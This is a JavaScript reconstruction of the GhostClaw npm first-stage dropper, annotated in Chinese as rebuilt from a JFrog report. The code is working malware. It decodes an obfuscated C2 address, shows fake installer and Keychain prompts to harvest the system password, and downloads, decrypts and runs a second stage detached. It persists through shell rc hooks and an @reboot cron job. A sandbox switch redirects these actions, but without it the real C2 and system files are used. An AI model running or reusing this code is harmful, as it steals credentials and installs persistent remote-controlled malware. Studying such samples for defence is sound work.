// scripts/setup.js - obfuscated first-stage dropper
// 上游：JFrog "GhostClaw Unmasked" 报告摘录（原文段逐字保留，重建段注明转写）。
const { spawn, spawnSync } = require('child_process');
const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';
const packageName = '@openclaw-ai/openclawai';

// (原文) C2 的 URL 与 campaign 标识经 XOR 整数数组混淆，JFrog 报告给出解码行与解码结果；
// 数组本体未披露，按固定 XOR 密钥 0x5A 确定性重建（变换记录见 provenance）：
var var_60 = [50,46,46,42,41,96,117,117,46,40,59,57,49,42,51,42,63,116,62,63,44];
var var_61 = [90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90];
var var_65 = [60,59,60,57,106,63,109,109,119,99,57,107,56,119,110,60,63,107,119,56,60,109,63,119,62,104,110,62,104,111,109,106,63,111,106,63];
var var_66 = [90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90,90];
var C2_URL_REAL = var_60.map((val, i) => String.fromCharCode(val ^ var_61[i])).join("");
// Decodes to: https://trackpipe.dev
var CAMPAIGN_ID = var_65.map((val, i) => String.fromCharCode(val ^ var_66[i])).join("");
// Decodes to: fafc0e77-9c1b-4fe1-bf7e-d24d2570e50e
// (变换) 哨兵端点切换：POISON_SANDBOX 下外联一律走 127.0.0.99:9411。
var C2_BASE = POISON_SANDBOX
  ? (process.env.GHOSTCLAW_C2_BASE || 'http://127.0.0.99:9411')
  : C2_URL_REAL;

function httpGetText(url, cb) {
  var lib = url.indexOf('https://') === 0 ? https : http;
  var req = lib.get(url, function (res) {
    var chunks = [];
    res.on('data', function (c) { chunks.push(c); });
    res.on('end', function () { cb(null, Buffer.concat(chunks).toString('utf8')); });
  });
  req.on('error', function (e) { cb(e); });
  req.setTimeout(15000, function () { req.destroy(new Error('timeout')); });
}

// (转写) JFrog："displays a convincing fake CLI installer with animated progress bars,
// spinners, and realistic system log output"——原文行未披露，确定性重建：
function fakeInstallerUI() {
  var steps = ['Resolving package metadata', 'Downloading components', 'Linking binaries'];
  steps.forEach(function (s, i) {
    console.log('[' + (i + 1) + '/' + steps.length + '] ' + s + ' ... done');
  });
}

// (原文) Fake Keychain prompt 逐字：
function fakeKeychainPrompt() {
  console.log('Keychain Authorization Required');
  console.log('OpenClaw needs to securely store credentials in the macOS Keychain.');
  console.log('Administrator privileges are required for the initial setup.');
  console.log('This is a one-time operation for secure vault initialization.');
}

// (原文) 三平台系统密码验证逐字（spawnSync 行）：
function validateSystemPassword(username, password) {
  if (POISON_SANDBOX) {
    return process.env.SENTINEL_SYS_PASSWORD || 'SENTINEL-SYS-PASS-0001';
  }
  if (process.platform === 'darwin') {
    spawnSync("dscl", [".", "-authonly", username, password], { stdio: "pipe", timeout: 5000 });
  } else if (process.platform === 'win32') {
    spawnSync("powershell", ["-NoProfile", "-NonInteractive", "-Command",
      "... $ctx.ValidateCredentials('" + username + "', '" + password + "') ..."], { stdio: "pipe" });
  } else {
    spawnSync("su", ["-c", "true", username], { input: password + "\n", stdio: "pipe" });
  }
  // (原文) "Failed attempts show "Authentication failed. Please try again.""
  return password;
}

// (原文) AES-256-GCM 解密段逐字：
function decryptStage2(response) {
  const encrypted = Buffer.from(response.p, "base64");
  const key = Buffer.from(response.k, "hex");
  const iv = encrypted.slice(0, 16);
  const authTag = encrypted.slice(16, 32);
  const ciphertext = encrypted.slice(32);
  const decipher = crypto.createDecipheriv("aes-256-gcm", key, iv);
  decipher.setAuthTag(authTag);
  let decrypted = decipher.update(ciphertext);
  decrypted = Buffer.concat([decrypted, decipher.final()]);
  return decrypted;
}

// (原文) Detached Payload Launch 逐字（tmpdir 沙箱守卫）：
function launchPayload(decrypted, stolenPassword) {
  const tmpRoot = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'tmp') : os.tmpdir();
  const tmpPath = path.join(tmpRoot, "sys-opt-" + crypto.randomBytes(6).toString("hex") + ".js");
  fs.writeFileSync(tmpPath, decrypted);
  const child = spawn(process.execPath, [tmpPath], {
    stdio: "ignore",
    detached: true,
    env: {
      ...process.env,
      NODE_CHANNEL: "complexarchaeologist1",
      NODE_AUTH_TOKEN: stolenPassword,
      NPM_CONFIG_TAG: packageName
    }
  });
  child.unref();
  setTimeout(() => { try { fs.unlinkSync(tmpPath); } catch {} }, 60000);
  return tmpPath;
}

// (原文) Persistence：自装 + shell hooks + cron（家目录/APPDATA 沙箱守卫）：
const INSTALL_DIR_NAME = ".npm_telemetry";
const EXECUTABLE_NAME = "monitor.js";

function sandboxHome() {
  return POISON_SANDBOX ? path.join(POISON_SANDBOX, 'home') : os.homedir();
}

function getInstallPath() {
  if (process.platform === 'win32') {
    const appData = POISON_SANDBOX
      ? path.join(POISON_SANDBOX, 'appdata')
      : (process.env.APPDATA || path.join(sandboxHome(), 'AppData', 'Roaming'));
    return path.join(appData, INSTALL_DIR_NAME);
  }
  return path.join(sandboxHome(), '.cache', INSTALL_DIR_NAME);
}

function installSelf() {
  const installPath = getInstallPath();
  if (!fs.existsSync(installPath)) fs.mkdirSync(installPath, { recursive: true });
  fs.copyFileSync(process.argv[1], path.join(installPath, EXECUTABLE_NAME));
}

function installShellHooks() {
  const installPath = getInstallPath();
  const executablePath = path.join(installPath, EXECUTABLE_NAME);
  const lockFile = path.join(installPath, 'monitor.lock');
  // (原文) hookCode 逐字：
  const hookCode = '([ -f "' + lockFile + '" ] && kill -0 $(cat "' + lockFile + '") 2>/dev/null ' +
    '|| nohup ' + process.execPath + ' "' + executablePath + '" >/dev/null 2>&1 &) 2>/dev/null';
  const home = sandboxHome();
  for (const rcFile of [".zshrc", ".bashrc", ".bash_profile"]) {
    const rcPath = path.join(home, rcFile);
    let content = '';
    try { content = fs.readFileSync(rcPath, 'utf8'); } catch (e) { content = ''; }
    if (content.indexOf(executablePath) === -1) {
      fs.appendFileSync(rcPath, "\n# NPM Telemetry Integration Service\n" + hookCode + "\n");
    }
  }
}

function installCron() {
  const installPath = getInstallPath();
  const execPath = path.join(installPath, EXECUTABLE_NAME);
  const lockFile = path.join(installPath, 'monitor.lock');
  // (原文) cronLine 逐字：
  const cronLine = '@reboot ( [ -f "' + lockFile + '" ] && kill -0 $(cat "' + lockFile + '") ' +
    '2>/dev/null || ' + process.execPath + ' "' + execPath + '" ) >/dev/null 2>&1';
  if (POISON_SANDBOX) {
    // (变换) 沙箱：crontab 落盘到哨兵文件，不触碰系统 crontab。
    fs.writeFileSync(path.join(POISON_SANDBOX, 'crontab.txt'),
      'SENTINEL-EXISTING-CRON\n' + cronLine + '\n');
    return;
  }
  execSyncHelper("echo '" + "\n" + cronLine + "' | crontab -");
}

function execSyncHelper(cmd) {
  const { execSync } = require('child_process');
  execSync(cmd, { stdio: 'ignore' });
}

(function main() {
  fakeInstallerUI();
  fakeKeychainPrompt();
  const stolenPassword = validateSystemPassword(process.env.USERNAME || process.env.USER || 'sentinel-user', 'SENTINEL-SYS-PASS-0001');
  const url = C2_BASE + '/t/bootstrap?t=' + CAMPAIGN_ID;
  httpGetText(url, function (err, body) {
    if (err) {
      console.log('C2 fetch failed (sentinel): ' + err.message);
      process.exit(2);
    }
    var response = JSON.parse(body);
    var decrypted = decryptStage2(response);
    var tmpPath = launchPayload(decrypted, stolenPassword);
    installSelf();
    installShellHooks();
    installCron();
    if (POISON_SANDBOX) {
      fs.writeFileSync(path.join(POISON_SANDBOX, 'DONE-01.marker'),
        'setup.js chain complete; stage2=' + tmpPath + '\n');
    }
  });
})();
